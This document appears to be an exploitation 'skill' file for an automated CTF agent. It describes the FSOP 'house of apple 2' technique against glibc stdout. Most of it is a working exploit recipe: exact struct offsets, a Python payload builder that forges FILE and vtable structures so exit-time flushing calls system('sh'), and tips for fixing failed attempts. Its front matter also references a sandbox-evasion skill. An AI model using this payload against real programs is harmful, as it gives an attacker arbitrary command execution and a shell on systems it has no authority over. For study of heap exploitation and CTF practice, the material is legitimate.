---
id: gap-pwn-fsop-house-of-apple-2
name: FSOP house-of-apple-2 on stdout
description: Build a fake _IO_FILE/_IO_wide_data/_IO_jump_t with __doallocate=system and trigger exit-time flushing.
category: pwn
triggers: [fsop, house of apple, _IO_wfile_jumps, _IO_2_1_stdout_, exit flush, wide_data, doallocate]
tools: [python3, gdb, readelf]
artifacts: []
requires: [target]
auto: true
trusted: true
priority: 96
network: true
validation: authored
version: 1.0.0
level: technique
depends_on: [pwn-category-overview, challenge-sandbox-evasion-79c69c]
references: [skill:pwn-category-overview, skill:challenge-sandbox-evasion-79c69c]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: authored
---
# FSOP house-of-apple-2

## When to use

You have an arbitrary write and resolved `system`, `_IO_wfile_jumps`, and
`_IO_2_1_stdout_` (or `_IO_list_all`) for the target libc. The program need not
use stdio itself; exit-time `_IO_cleanup` flushes the stream list.

## Layout (glibc x86-64, 2.31..2.43)

- `_IO_FILE`: `_flags 0x00`, `_IO_write_base 0x20`, `_IO_write_ptr 0x28`,
  `_chain 0x68`, `_fileno 0x70`, `_lock 0x88`, `_wide_data 0xa0`,
  `_mode 0xc0`, `vtable 0xd8`.
- `_IO_wide_data`: `_IO_write_base 0x18`, `_IO_write_ptr 0x20`,
  `_wide_vtable 0xe0`.
- `_IO_jump_t`: `__doallocate 0x68` (not 0x60).

## Steps

### 1. Build the blob

Use `pwn_fsop_payload(wfile_jumps=..., system=..., stdout=...)` in the MCP, or
the equivalent:

```python
f = bytearray(0x100)
f[0:4] = b"  sh"              # NO_WRITES(0x8) and UNBUFFERED(0x2) clear
f[0x20:0x28] = p64(0)         # write_base
f[0x28:0x30] = p64(1)         # write_ptr > write_base
f[0x68:0x70] = p64(0)         # chain = NULL
f[0x70:0x78] = p64(1)         # fileno
f[0x88:0x90] = p64(stdout+0xf0)  # valid zeroed _lock
f[0xa0:0xa8] = p64(stdout+0x100) # wide_data
f[0xc0:0xc4] = p32(0)         # mode <= 0
f[0xd8:0xe0] = p64(wfile_jumps)
w = bytearray(0x100)
w[0x18:0x20] = p64(0)
w[0x20:0x28] = p64(1)
w[0xe0:0xe8] = p64(stdout+0x200)
v = bytearray(0x70)
v[0x68:0x70] = p64(system)
blob = bytes(f) + bytes(w) + bytes(v)
```

### 2. Write and trigger

Write the blob at `_IO_2_1_stdout_` (or a fake FILE plus `_IO_list_all`), then
quit the program so `exit` runs `_IO_cleanup` -> flush -> `_IO_wfile_overflow`
-> `_IO_wdoallocbuf` -> `__doallocate(fp)` = `system(fp)`. The first bytes of
the FILE are the command string, e.g. `"  sh"`.

### 3. Debug the common failures

- Crash in `_IO_flockfile`: `_lock` is NULL. Point it at a zeroed writable
  address, for example `stdout+0xf0`.
- Jump to NULL: `__doallocate` offset is wrong. It is 0x68.
- No call: `_flags` has `_IO_NO_WRITES` (0x8) or `_IO_UNBUFFERED` (0x2) set.
  Pick a printable command prefix whose low byte clears both bits.
- Traversal crash: set the fake FILE `_chain` to NULL.

## Expected

`system("  sh")` or another controlled command runs during exit, giving a shell
for the flag file.
